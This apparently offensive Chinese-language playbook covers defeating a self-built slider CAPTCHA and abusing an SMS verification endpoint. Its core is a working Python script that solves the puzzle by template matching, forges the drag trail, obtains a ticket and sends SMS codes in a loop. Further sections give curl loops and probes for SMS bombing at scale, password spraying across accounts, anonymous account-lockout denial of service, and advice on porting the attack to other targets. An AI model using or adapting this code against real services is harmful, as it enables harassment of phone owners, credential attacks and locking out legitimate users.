# 自研拼图滑块 + 短信发码面：自动求解与滥用

## 0. 指纹 / 入口

```
GET /api/v1/auth/captcha HTTP/2
Host: <TARGET>
User-Agent: <任意浏览器 UA>

200 {"bg":"data:image/png;base64,...",
     "piece":"data:image/png;base64,...",
     "width":280,"height":156,"pieceSize":56,"y":58,
     "captchaId":"92f6..."}
```

关键点：底图**不带缺口阴影/不带挖孔**，拼图块单独给出（alpha 通道即形状），
缺口位置完全由客户端计算 → 服务端只校验 offset+trail 数值，不校验行为轨迹真实性。

## 1. 求解 + 换 ticket + 发码（单脚本）

```python
#!/usr/bin/env python3
# usage: python slider_ncc_ticket_sms_abuse.py https://<TARGET> --mobile 19900000000 [--scene REGISTER]
import base64, io, json, argparse, random, time
import numpy as np
from PIL import Image
import requests

ap = argparse.ArgumentParser()
ap.add_argument("base")
ap.add_argument("--mobile", default="19900000000")
ap.add_argument("--scene",  default="REGISTER")
ap.add_argument("--repeat", type=int, default=1)   # 连打次数，用于验证"无行为风控"
a = ap.parse_args()

S = requests.Session()
S.trust_env = False            # 关键：不走系统代理，避免中间层改写响应
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
S.headers.update({"User-Agent": UA, "Accept": "application/json",
                  "Content-Type": "application/json",
                  "Origin": a.base, "Referer": a.base + "/login"})

def b64img(s):
    return Image.open(io.BytesIO(base64.b64decode(s.split(",")[-1])))

def ncc_offset(bg, piece, y0):
    """piece 的 alpha>160 区域作为模板，在 bg 的 y0 横向带内逐列求归一化互相关(NCC)"""
    b = np.asarray(bg.convert("L"), dtype=np.float64)
    p = np.asarray(piece.convert("RGBA"))
    ys, xs = np.nonzero(p[..., 3] > 160)             # 只看不透明像素（拼图形状）
    top, left = ys.min(), xs.min()
    ph, pw = ys.max() - ys.min() + 1, xs.max() - xs.min() + 1
    patch = p[top:top+ph, left:left+pw]
    m = patch[..., 3] > 160
    tmpl = patch[..., :3].mean(axis=2).astype(np.float64)
    band = b[y0:y0+ph]
    best_c, best_x = -2.0, -1
    for x in range(0, band.shape[1] - pw + 1):
        win = band[:, x:x+pw]
        t = tmpl[m]; v = win[m]
        t = t - t.mean(); v = v - v.mean()
        den = np.sqrt((t*t).sum() * (v*v).sum())
        if den == 0:
            continue
        c = float((t*v).sum() / den)
        if c > best_c:
            best_c, best_x = c, x
    return best_x, best_c

def make_trail(x_target, steps=20, t_end=1000):
    """线性采样轨迹字符串：0,0;t,x;...;t_end,x_target。
       服务端只把它当数值，不做真实鼠标事件/时间戳校验。"""
    pts = []
    for i in range(steps + 1):
        r = i / steps
        pts.append(f"{int(t_end*r)},{int(x_target*r)}")
    return ";".join(pts)

for i in range(a.repeat):
    r = S.get(f"{a.base}/api/v1/auth/captcha", timeout=20)
    d = r.json()
    bg, piece = b64img(d["bg"]), b64img(d["piece"])
    off, c = ncc_offset(bg, piece, int(d.get("y", 58)))
    trail = make_trail(off)
    v = S.post(f"{a.base}/api/v1/auth/captcha/verify",
               json={"captchaId": d["captchaId"], "offset": off, "trail": trail}, timeout=20)
    print(f"[{i}] offset={off} ncc={c:.3f} verify={v.status_code} {v.text[:120]}")
    if v.status_code != 200 or not v.json().get("ok"):
        time.sleep(2); continue
    ticket = v.json()["ticket"]
    s = S.post(f"{a.base}/api/v1/auth/sms/send",
               json={"mobile": a.mobile, "scene": a.scene,
                     "captchaId": d["captchaId"], "captchaCode": ticket}, timeout=20)
    print(f"[{i}] sms/send {s.status_code} {s.text[:200]}")
    time.sleep(1)
```

实测样本：`offset=191 ncc=0.901 → 200 {"ok":true,"ticket":"<ticket>"}`，
随后 `sms/send {"mobile":"19900000000","scene":"REGISTER","captchaId":"<cid>","captchaCode":"<ticket>"}`
→ `200 {"provider":"ALIYUN","ok":true,"message":"验证码已发送"}`。

## 2. 限速面判据（决定能不能规模化）

| 探测 | 期望结果 | 结论 |
|---|---|---|
| 同号码 60s 内二次发码 | 400 `{"message":"发送过于频繁，请 60 秒后再试"}` | 有每号码冷却 |
| 对已打满的号码发码 | 400 `{"message":"短信发送失败：触发号码天级流控Permits:40"}` | 上游阿里云 40 条/天/号码，且**错误原文回显**（泄露供应商与阈值） |
| 换手机号立即发 | 200 ok | 计数器只按号码，无全局/IP 级 |

→ 可批量对大量号码轰炸；单号码上限 40 条/天，成本侧由厂商承担。

## 3. 登录锁定面判据（只按账号，不限 IP）

```bash
# A. 跨账号：同一出口 IP，19s 内对 10 个不同号码各试 1 次错口令
for m in 19977770010 19977770011 ... 19977770019; do
  curl -s -o /dev/null -w "%{http_code} " --noproxy '*' \
    -H 'Content-Type: application/json' \
    -d "{\"mobile\":\"$m\",\"password\":\"WrongPass1\"}" \
    https://<TARGET>/api/v1/auth/login
done
# 期望：全部 400 {"message":"手机号或密码错误"}，无一条 429

# B. 同账号：连打错口令
#   第 1~8 次 400 "手机号或密码错误"
#   第 9 次起 429 {"message":"安全操作过于频繁，请稍后重试"}
#   约 10 分钟后同号恢复 400（自解）

# C. 伪造来源头无效（锁定键不含客户端可控字段）
curl ... -H 'X-Forwarded-For: 1.2.3.4' ...
curl ... -H 'X-Real-IP: 1.2.3.4' ...
curl ... -H 'Client-IP: 1.2.3.4' ...
curl ... -H 'Forwarded: for=1.2.3.4' ...
# 全部仍 429 → 计数键只有手机号
```

结论三条：
1. **无源 IP 限速** → 单出口可对海量账号各试 1~8 次，做凭据强度验证/口令复用验证（账号枚举需另找 oracle，此接口文案统一）。
2. **8 次即可锁任意号码约 10 分钟** → 匿名锁定 DoS（对未注册号码同样生效，口径验证时注意别打真实用户）。
3. 上游阿里云错误原文回显 → 泄露短信供应商与天级配额，便于估算成本/批量节奏。

## 4. 换目标时的适配点

- 只改三处：captcha 取图接口、verify 的字段名（offset/trail、x/y、captchaId/key）、发码接口字段名（captchaCode/ticket/token）。
- 若 bg 已挖孔（背景被模糊/有阴影）→ 改双图差分（fullbg - bg），此时模板匹配换为连通域法。
- 若返回的 trail 被服务端做真实事件校验（时间戳单调/中间点抖动）→ 升级为贝塞尔+抖动轨迹，或改用浏览器 CDP 真拖。
- 判据永远是「verify 200 + ok:true + 拿到 ticket」再谈后续，不要只凭 offset 数值下结论。